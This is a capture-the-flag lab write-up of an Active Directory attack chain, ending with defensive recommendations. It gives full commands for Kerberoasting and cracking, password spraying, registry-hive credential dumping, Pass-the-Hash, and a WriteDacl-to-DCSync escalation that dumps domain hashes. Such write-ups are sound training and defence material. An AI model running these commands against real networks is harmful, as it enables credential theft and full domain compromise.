# Messenger (Medium) - Active Directory (multi-host)

**HackSmarter lab:** https://www.hacksmarter.org/courses/ff745240-1b1d-46fe-996a-0a567474fd15/take

> **Chain:** foothold as `kyoma` -> Kerberoast `svc_backup` -> abuse its group-write to add into `FILE MANAGEMENT` (nested into DEV/HR) -> spray a recovered password -> WinRM to `FILESRV01` -> remote registry-hive backup (SAM/SYSTEM/SECURITY) -> `moeka` NT hash -> Pass-the-Hash to `MSGSRV01` -> loot a spreadsheet for `moeka`'s cleartext -> pivot to `braun` (Output Messenger app creds) -> `braun` holds WriteDacl on the domain -> grant+DCSync -> Administrator hash -> Pass-the-Hash to `DC01` -> root flag.
> All passwords, hashes and flags are per-deployment and redacted; the chain is the point.

## Foothold -> Kerberoast
```
$ nxc smb $DC -u kyoma -p '<pw>' --shares
$ impacket-GetUserSPNs $DOMAIN/kyoma:'<pw>' -dc-ip $DC -request    # svc_backup TGS
$ hashcat -m 13100 svc_backup.tgs rockyou.txt                      # -> <svc_backup-pw>
```

## svc_backup -> group write -> spray -> FILESRV01
`svc_backup` can add members to `FILE MANAGEMENT`, which is nested into groups that grant share
access. Add a controlled principal, then spray the recovered credential to find where it is reused:
```
$ bloodyAD --host $DC -d $DOMAIN -u svc_backup -p '<svc_backup-pw>' add groupMember 'FILE MANAGEMENT' <me>
$ nxc smb $DC -u users.txt -p '<reused-pw>' --continue-on-success  # -> a live account -> WinRM on FILESRV01
```

## FILESRV01 -> hive backup -> moeka hash -> PtH
With WinRM on the file server and SeBackup-class rights, back up the registry hives remotely and
extract local secrets offline (cleaner than touching LSASS):
```
$ impacket-reg $DOMAIN/<user>:'<pw>'@FILESRV01 backup -o \\FILESRV01\C$\temp
$ impacket-secretsdump -sam sam.save -system system.save -security security.save LOCAL   # -> moeka NT hash
$ nxc smb MSGSRV01 -u moeka -H <moeka-nt-hash>                     # Pass-the-Hash
```

## MSGSRV01 -> braun -> WriteDacl -> DCSync
A spreadsheet on MSGSRV01 holds `moeka`'s cleartext, which in turn unlocks the Output Messenger app
and the `braun` account. `braun` has WriteDacl on the domain object: grant yourself replication
rights and DCSync:
```
$ impacket-dacledit -action write -rights DCSync -principal braun -target $DOMAIN \
    $DOMAIN/braun:'<braun-pw>' -dc-ip $DC
$ impacket-secretsdump $DOMAIN/braun:'<braun-pw>'@$DC            # -> Administrator NT hash
$ nxc winrm DC01 -u Administrator -H <admin-nt-hash> -x 'type C:\Users\Administrator\Desktop\root.txt'
```

## Why it works
A chain of individually-small misconfigurations: a Kerberoastable service account, a service account
with group-write, credential reuse across accounts, SeBackup on a file server (hive theft without
LSASS), secrets in a shared spreadsheet, and a user holding WriteDacl on the domain (one grant from
DCSync).

## Defence
- Long random passwords on service accounts (defeats Kerberoast); gMSA where possible.
- No credential reuse; force rotation; never store cleartext in shared files.
- Remove non-tier0 WriteDacl/WriteOwner on the domain head; audit with BloodHound.
- Treat SeBackup/SeRestore as admin-equivalent; restrict remote registry.
